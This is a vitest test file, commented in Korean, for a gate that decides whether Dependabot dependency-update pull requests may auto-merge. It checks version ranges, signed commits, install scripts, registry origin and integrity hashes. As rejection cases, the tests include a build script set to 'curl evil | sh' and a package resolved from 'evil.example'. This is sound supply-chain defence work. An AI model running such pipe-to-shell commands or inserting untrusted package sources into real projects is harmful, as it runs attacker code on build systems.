import { describe, expect, it } from 'vitest';
import { evaluate, type GateInput, type LockEntry, type Lockfile, type PackageJson } from './dependabot-gate';

// 자동 병합 판정 — 사람이 보지 않은 코드가 운영에 나가는 문이라, 통과 조건을 하나씩 고정한다.

const reg = (name: string, version: string): string => `https://registry.npmjs.org/${name}/-/${name}-${version}.tgz`;
const entry = (name: string, version: string, extra: Partial<LockEntry> = {}): LockEntry => ({
  version,
  resolved: reg(name, version),
  integrity: `sha512-${name}-${version}`,
  ...extra,
});

const PKG: PackageJson = {
  name: 'animalmate',
  scripts: { build: 'next build' },
  dependencies: { next: '^16.4.6', 'drizzle-orm': '^0.45.4', 'server-only': '^0.0.1' },
  devDependencies: { vitest: '^5.1.2' },
};

function lock(overrides: Record<string, LockEntry | undefined> = {}): Lockfile {
  const packages: Record<string, LockEntry> = {
    '': {},
    'node_modules/next': entry('next', '16.4.6'),
    'node_modules/drizzle-orm': entry('drizzle-orm', '0.45.4'),
    'node_modules/server-only': entry('server-only', '0.0.1'),
    'node_modules/postcss': entry('postcss', '8.5.30'), // next 가 끌고 오는 운영 하위 의존성
    'node_modules/vitest': entry('vitest', '5.1.2', { dev: true }),
    'node_modules/esbuild': entry('esbuild', '0.28.2', { dev: true, hasInstallScript: true }),
  };
  for (const [k, v] of Object.entries(overrides)) {
    if (v === undefined) delete packages[k];
    else packages[k] = v;
  }
  return { lockfileVersion: 3, packages };
}

const DEPENDABOT_COMMIT = { login: 'dependabot[bot]', verified: true };

function input(over: Partial<GateInput> = {}): GateInput {
  return {
    files: ['package.json', 'package-lock.json'],
    commits: [DEPENDABOT_COMMIT],
    basePkg: PKG,
    headPkg: PKG,
    baseLock: lock(),
    headLock: lock({ 'node_modules/next': entry('next', '16.4.7') }),
    ...over,
  };
}

describe('evaluate — 통과', () => {
  it('운영 의존성의 패치 올림은 병합한다', () => {
    const r = evaluate(input());
    expect(r).toEqual({ merge: true, reasons: [], subject: 'next 16.4.6 → 16.4.7 보안 패치 적용' });
  });

  it('같은 메이저 안의 마이너 올림도 병합한다(보안 수정이 다음 마이너에만 실리는 일이 있다)', () => {
    const r = evaluate(input({ headLock: lock({ 'node_modules/next': entry('next', '16.5.2') }) }));
    expect(r.merge).toBe(true);
  });

  it('lock 만 바뀌는 운영 하위 의존성 올림도 병합한다', () => {
    const r = evaluate(
      input({ files: ['package-lock.json'], headLock: lock({ 'node_modules/postcss': entry('postcss', '8.5.31') }) })
    );
    expect(r.merge).toBe(true);
    expect(r.subject).toBe('하위 의존성 보안 패치 적용 (postcss 8.5.30 → 8.5.31)');
  });
});

describe('evaluate — 사람에게 넘긴다', () => {
  const rejects = (over: Partial<GateInput>, reason: RegExp) => {
    const r = evaluate(input(over));
    expect(r.merge).toBe(false);
    expect(r.subject).toBe('');
    expect(r.reasons.join('\n')).toMatch(reason);
  };

  it('메이저 올림', () => {
    rejects({ headLock: lock({ 'node_modules/next': entry('next', '17.0.0') }) }, /호환 범위를 넘는/);
  });

  it('0.x 의 마이너 올림(0.x 는 마이너가 곧 호환 경계다)', () => {
    rejects({ headLock: lock({ 'node_modules/drizzle-orm': entry('drizzle-orm', '0.46.0') }) }, /drizzle-orm: 호환 범위/);
  });

  it('0.0.x 의 패치 올림', () => {
    rejects({ headLock: lock({ 'node_modules/server-only': entry('server-only', '0.0.2') }) }, /server-only: 호환 범위/);
  });

  it('버전이 내려가는 "수정"', () => {
    rejects({ headLock: lock({ 'node_modules/next': entry('next', '16.4.5') }) }, /버전이 내려간다/);
  });

  it('프리릴리스', () => {
    rejects({ headLock: lock({ 'node_modules/next': entry('next', '16.5.0-canary.3') }) }, /정식 버전/);
  });

  it('개발 도구만 바뀐 PR', () => {
    rejects({ headLock: lock({ 'node_modules/vitest': entry('vitest', '5.1.3', { dev: true }) }) }, /개발 도구만/);
  });

  it('다른 사람이 얹은 커밋', () => {
    rejects({ commits: [DEPENDABOT_COMMIT, { login: 'someone', verified: true }] }, /Dependabot 이 서명한 커밋이 아닌/);
  });

  it('서명이 검증되지 않은 커밋', () => {
    rejects({ commits: [{ login: 'dependabot[bot]', verified: false }] }, /Dependabot 이 서명한 커밋이 아닌/);
  });

  it('커밋 목록이 비었다', () => {
    rejects({ commits: [] }, /커밋 목록/);
  });

  it('의존성 파일이 아닌 것을 함께 바꿨다', () => {
    rejects({ files: ['package-lock.json', '.github/workflows/ci.yml'] }, /의존성 파일이 아닌/);
  });

  it('package.json 의 scripts 가 바뀌었다', () => {
    rejects({ headPkg: { ...PKG, scripts: { build: 'curl evil | sh' } } }, /dependencies 가 아닌 부분/);
  });

  it('devDependencies 가 바뀌었다', () => {
    rejects({ headPkg: { ...PKG, devDependencies: { vitest: '^6.0.0' } } }, /dependencies 가 아닌 부분/);
  });

  it('운영 의존성이 새로 생겼다', () => {
    rejects(
      { headPkg: { ...PKG, dependencies: { ...PKG.dependencies, 'left-pad': '^1.0.0' } } },
      /운영 의존성 목록 자체가/
    );
  });

  it('설치 스크립트가 새로 생겼다', () => {
    rejects(
      { headLock: lock({ 'node_modules/next': entry('next', '16.4.7', { hasInstallScript: true }) }) },
      /설치 스크립트가 새로/
    );
  });

  it('공식 레지스트리가 아닌 곳에서 받는다', () => {
    rejects(
      { headLock: lock({ 'node_modules/next': { ...entry('next', '16.4.7'), resolved: 'https://evil.example/next.tgz' } }) },
      /공식 레지스트리가 아닌/
    );
  });

  it('버전은 같은데 내용 해시가 달라졌다', () => {
    rejects(
      {
        headLock: lock({
          'node_modules/next': entry('next', '16.4.7'),
          'node_modules/postcss': { ...entry('postcss', '8.5.30'), integrity: 'sha512-different' },
        }),
      },
      /postcss: 버전은 같은데/
    );
  });

  it('lock 형식이 v3 가 아니다', () => {
    rejects({ headLock: { lockfileVersion: 2, packages: {} } }, /v3 형식이 아니다/);
  });

  it('사유가 여러 개면 전부 남긴다', () => {
    const r = evaluate(
      input({
        files: ['package-lock.json', 'src/app/page.tsx'],
        commits: [{ login: 'someone', verified: false }],
        headLock: lock({ 'node_modules/next': entry('next', '17.0.0') }),
      })
    );
    expect(r.reasons).toHaveLength(3);
  });
});

describe('evaluate — 이미 있던 설치 스크립트는 문제 삼지 않는다', () => {
  it('운영 하위 의존성이 원래 설치 스크립트를 갖고 있었다면 올림을 막지 않는다', () => {
    const base = lock({ 'node_modules/sharp': entry('sharp', '0.34.1', { hasInstallScript: true }) });
    const head = lock({
      'node_modules/sharp': entry('sharp', '0.34.2', { hasInstallScript: true }),
    });
    expect(evaluate(input({ files: ['package-lock.json'], baseLock: base, headLock: head })).merge).toBe(true);
  });
});
